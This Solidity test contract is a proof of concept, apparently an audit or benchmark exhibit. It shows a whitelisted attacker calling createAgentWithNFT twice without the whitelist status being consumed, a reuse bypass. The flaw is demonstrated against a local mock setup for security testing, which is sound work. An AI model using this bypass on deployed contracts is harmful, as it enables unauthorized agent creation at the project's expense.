// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(attacker);
        nft.mint(attacker, 1);
        nft.mint(attacker, 2);

        bytes32 pid1 = bytes32(uint256(0x1001));
        bytes32 pid2 = bytes32(uint256(0x1002));

        vm.startPrank(attacker);

        bool ok1 = _bypass(
            "whitelistedCreateAgentWithNFT_first",
            address(blueprint),
            abi.encodeWithSignature(
                "createAgentWithNFT(bytes32,string,address,string,uint256)",
                pid1,
                "prop1",
                address(0),
                "url1",
                1
            )
        );
        assertTrue(ok1, "first createAgentWithNFT failed");
        assertEq(uint8(blueprint.whitelistUsers(attacker)), 1, "whitelist status consumed after first agent");

        bool ok2 = _bypass(
            "whitelistedRepeatsCreateAgentWithNFT",
            address(blueprint),
            abi.encodeWithSignature(
                "createAgentWithNFT(bytes32,string,address,string,uint256)",
                pid2,
                "prop2",
                address(0),
                "url2",
                2
            )
        );
        assertTrue(ok2, "second createAgentWithNFT failed");

        vm.stopPrank();

        assertEq(uint8(blueprint.whitelistUsers(attacker)), 1, "whitelist status changed");
        assertEq(uint8(blueprint.nftTokenIdMap(1)), 2, "tokenId 1 not marked Pickup");
        assertEq(uint8(blueprint.nftTokenIdMap(2)), 2, "tokenId 2 not marked Pickup");
    }
}
